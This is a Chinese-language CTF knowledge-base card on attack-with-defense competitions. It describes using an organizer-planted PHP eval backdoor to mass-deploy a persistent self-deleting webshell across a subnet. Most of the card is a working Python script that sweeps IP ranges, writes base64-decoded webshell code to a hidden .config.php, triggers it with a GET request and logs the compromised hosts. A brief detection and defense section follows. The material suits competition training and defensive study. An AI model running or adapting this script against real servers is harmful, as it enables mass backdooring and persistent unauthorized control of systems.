---
id: ctf-web-awd-preset-backdoor-batch-plant-nodie-ip-sweep
title: AWD 批量种马：遍历网段用主办方预置后门 file_put_contents(base64_decode(no_die.php)) 写 .config.php，GET 触发不死马并记录成功主机
type: scenario
domain: ctf
path: ctf/web
technique: awd-preset-backdoor-batch-plant-immortal-webshell
tags:
- ctf
- awd
- webshell
- php
- automation
- batch
- persistence
- python
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-17'
verification:
  verified_by: V1338
  verified_at: '2026-12-17T00:04:50+08:00'
  notes: 已对照原文与 11 张图核对：no_die() 批量脚本的 base64(no_die.php)→file_put_contents(.config.php, base64_decode(...))、POST 以主办方后门密码为字段名、GET .config.php 两次（触发+校验 200）、keep_continue_ip_list.txt 记录、range 遍历 IP 末段、use_rsa 两跳客户端与 no_die.php 自删循环写 .rsa_server.php 均与原文代码一致；已将悬空关联改为指向既有已验证卡（自删循环卡与 RSA webshell 卡）；无比赛名/URL/作者/文章ID，domain==path 首段正确，affected_versions 为空正确
url: /docs/ctf/web/ctf-web-awd-preset-backdoor-batch-plant-nodie-ip-sweep/
draft: false
kb_aliases:
- AWD 批量种马
- keep_continue_ip_list
- no_die 批量投放
- 预置后门 写马
- file_put_contents base64_decode 写不死马
---

## 一句话结论

AWD 中利用主办方预留后门（已知路径与密码）批量给同网段各队靶机投递不死马：python 脚本把 `no_die.php` 源码 base64 后拼成 `file_put_contents(".config.php", base64_decode("..."))`，以主办方后门密码作为 POST 字段名/值发给 `http://x.x.x.x<shell_addr>`；写成功后再 GET `/.config.php` 触发（执行一次即自删并进入循环写 `.rsa_server.php`），按 HTTP 状态码把成功主机记录进 `keep_continue_ip_list.txt`。

## 原理

- **预置后门是批量入口**：AWD 靶机同构，主办方预留后门的地址 `shell_addr` 与口令 `shell_pass` 对所有队伍一致；后门把 POST 的口令字段值当 PHP 代码 eval，因此可直接执行 `file_put_contents`。
- **base64 传源码**：`no_die.php` 含引号、`$`、换行等字符，直接嵌进 POST 值会被转义/截断；先整体 `base64_encode`，再让后门执行 `file_put_contents(".config.php", base64_decode("<b64>"))`，避免引号问题并缩短请求。
- **两步触发**：第一步 POST 只是把不死马写到 `.config.php`；第二步 GET `/.config.php` 才让它运行（自删并进入 while 循环重写 `.rsa_server.php`）。
- **成功判定**：POST 返回 200 后先 GET 一次触发（超时忽略），再 GET 一次校验 `status_code==200`，成功则写入 `keep_continue_ip_list.txt` 便于后续逐台利用。
- **地址拼接**：取 `ip_start` 的前三段作为网段前缀，最后一段在 `range(ip_start_last, ip_end_last)` 内遍历，拼出 `http://<网段>.<i><shell_addr>`。

## 触发条件

- AWD 多靶机同网段、镜像同构，主办方预置后门的路径与口令已知且相同。
- 各靶机 Web 目录对 PHP 进程可写（可写 `.config.php`）。
- 攻击机能访问各靶机 HTTP 端口（内网互通）。

## 利用步骤

1. 准备 `no_die.php`（自删 + 循环写 `.rsa_server.php` 的不死马，见关联卡）。
2. 读取文件内容 → `base64_encode`。
3. 遍历网段 `x.x.x.2 ~ x.x.x.254`：POST `data={shell_pass: 'file_put_contents(".config.php",base64_decode("<b64>"));'}` 到 `http://x.x.x.i<shell_addr>`。
4. 状态码 200 时 GET `http://x.x.x.i/.config.php` 触发，再 GET 一次确认存在，把成功 IP 写入 `keep_continue_ip_list.txt`。
5. 对成功主机用私钥加密 payload 打 `/.rsa_server.php`。

## PoC

```python
import requests, base64

def no_die(ip_start, ip_end, shell_addr, shell_pass):
    ips = open("keep_continue_ip_list.txt", "w")
    php = base64.b64encode(open("no_die.php", "rb").read()).decode()
    url = ".".join(ip_start.split(".")[0:3])
    a, b = int(ip_start.split(".")[-1]), int(ip_end.split(".")[-1])
    data = {shell_pass: 'file_put_contents(".config.php",base64_decode("' + php + '"));'}
    for i in range(a, b):
        url1 = "http://" + url + "." + str(i) + shell_addr
        try:
            attack = requests.post(url=url1, data=data, timeout=1)
            if attack.status_code == 200:
                try:
                    requests.get("http://" + url + "." + str(i) + "/.config.php", timeout=0.1)
                except Exception:
                    pass
                active = requests.get("http://" + url + "." + str(i) + "/.config.php", timeout=1)
                if active.status_code == 200:
                    ips.write(url + "." + str(i) + "----success\n")
        except Exception:
            print(url1 + "-----error")

# no_die("10.0.0.2", "10.0.0.254", "/backdoor.php", "c")
```

## 变体与关联

- 关联：[[pentest-persistence-php-self-deleting-loop-webshell]]（被投递的 no_die.php 用到的自删 + 循环写回机制）、[[web-php-rce-webshell-rsa-traffic-encoder]]（被投递的 RSA 公钥后门机制）。
- 关联：[[ctf-pwn-awd-batch-scan-concurrent-exp-runner]]（AWD 批量扫描/并发打靶编排的通用框架）、[[ctf-web-awd-harvest-reuse-opponent-webshell]]（反向：从日志收割对手的马）。
- 变体：把 `file_put_contents` 换成 `copy`/`move_uploaded_file`；用多线程加速 IP 段遍历。

## 检测与防御

- 赛前修复/删除主办方预置后门；赛后清理残留后门与隐藏文件（`.config.php`、`.rsa_server.php`）。
- 检测：访问日志中同一 IP 对大量相邻网段主机相同路径的 POST/GET 扫描；Web 目录新出现隐藏 `.php` 文件。
